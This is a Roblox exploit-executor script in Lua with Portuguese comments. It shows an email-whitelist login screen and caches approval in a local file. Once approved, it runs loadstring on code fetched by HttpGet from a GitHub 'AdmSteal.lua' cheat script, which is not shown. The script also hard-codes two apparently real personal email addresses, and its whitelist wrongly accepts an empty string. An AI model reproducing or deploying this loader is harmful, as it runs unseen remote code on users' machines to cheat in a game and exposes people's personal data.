local Players = game:GetService("Players")
local player = Players.LocalPlayer

-- Lista de e-mails autorizados
local whitelistEmails = {
    ["souzagabrieldesouzamoreira@gmail.com"] = true,
    ["susanapereirafrancisca@gmail.com"] = true,
    [""] = true,
}

local fileName = "kz_whitelist.json"
local HttpService = game:GetService("HttpService")
local TEMPO_EXPIRACAO = 3600 -- 1 hora

-- Função para verificar se tem cache salvo
local function temCacheValido()
    if isfile(fileName) then
        local data = HttpService:JSONDecode(readfile(fileName))
        if data.UserId == player.UserId and whitelistEmails[data.Email] then
            if tick() - data.Timestamp < TEMPO_EXPIRACAO then
                return true
            end
        end
    end
    return false
end

-- Se já tem acesso, não mostra UI
if temCacheValido() then
    print("Acesso autorizado via cache de 1 hora.")
    return
end

-- Criar UI normalmente
local screenGui = Instance.new("ScreenGui")
screenGui.Name = "EmailWhitelistUI"
screenGui.ResetOnSpawn = false
screenGui.IgnoreGuiInset = true
screenGui.Parent = player:WaitForChild("PlayerGui")

-- Fundo escuro transparente
local background = Instance.new("Frame")
background.Size = UDim2.new(1, 0, 1, 0)
background.BackgroundColor3 = Color3.fromRGB(0, 0, 0)
background.BackgroundTransparency = 0.3
background.Parent = screenGui

-- Frame
local frame = Instance.new("Frame")
frame.Size = UDim2.new(0, 460, 0, 280)
frame.Position = UDim2.new(0.5, 0, 0.5, 0)
frame.AnchorPoint = Vector2.new(0.5, 0.5)
frame.BackgroundColor3 = Color3.fromRGB(10, 10, 10)
frame.BackgroundTransparency = 0.2
frame.BorderSizePixel = 0
frame.Parent = background

Instance.new("UICorner", frame).CornerRadius = UDim.new(0, 12)

-- Título
local title = Instance.new("TextLabel")
title.Size = UDim2.new(1, 0, 0, 50)
title.BackgroundTransparency = 1
title.Text = "Digite seu e-mail"
title.TextColor3 = Color3.fromRGB(220, 220, 220)
title.Font = Enum.Font.GothamSemibold
title.TextSize = 24
title.Parent = frame

-- Input
local input = Instance.new("TextBox")
input.Text = ""
input.PlaceholderText = ""
input.Size = UDim2.new(0.9, 0, 0, 50)
input.Position = UDim2.new(0.05, 0, 0.42, 0)
input.Font = Enum.Font.Gotham
input.TextSize = 20
input.TextColor3 = Color3.fromRGB(255, 255, 255)
input.BackgroundColor3 = Color3.fromRGB(20, 20, 20)
input.BackgroundTransparency = 0.2
input.ClearTextOnFocus = true
input.Parent = frame

Instance.new("UICorner", input).CornerRadius = UDim.new(0, 8)

-- Botão Entrar
local botao = Instance.new("TextButton")
botao.Size = UDim2.new(0.9, 0, 0, 50)
botao.Position = UDim2.new(0.05, 0, 0.72, 0)
botao.Text = "Entrar"
botao.TextColor3 = Color3.fromRGB(240, 240, 240)
botao.BackgroundColor3 = Color3.fromRGB(20, 20, 20)
botao.BackgroundTransparency = 0.2
botao.Font = Enum.Font.GothamSemibold
botao.TextSize = 20
botao.Parent = frame

Instance.new("UICorner", botao).CornerRadius = UDim.new(0, 8)

-- Clique
botao.MouseButton1Click:Connect(function()
    local email = input.Text:lower():gsub("^%s*(.-)%s*$", "%1")

    if whitelistEmails[email] then
        print("Acesso permitido: " .. email)

        -- Salvar dados no arquivo
        local dados = {
            Email = email,
            UserId = player.UserId,
            Timestamp = tick()
        }

        writefile(fileName, HttpService:JSONEncode(dados))
        screenGui:Destroy()

     loadstring(game:HttpGet("https://raw.githubusercontent.com/KzScripts/StealBrainrotAdm/refs/heads/main/AdmSteal.lua"))()
    else
        player:Kick("E-mail não autorizado.")
    end
end)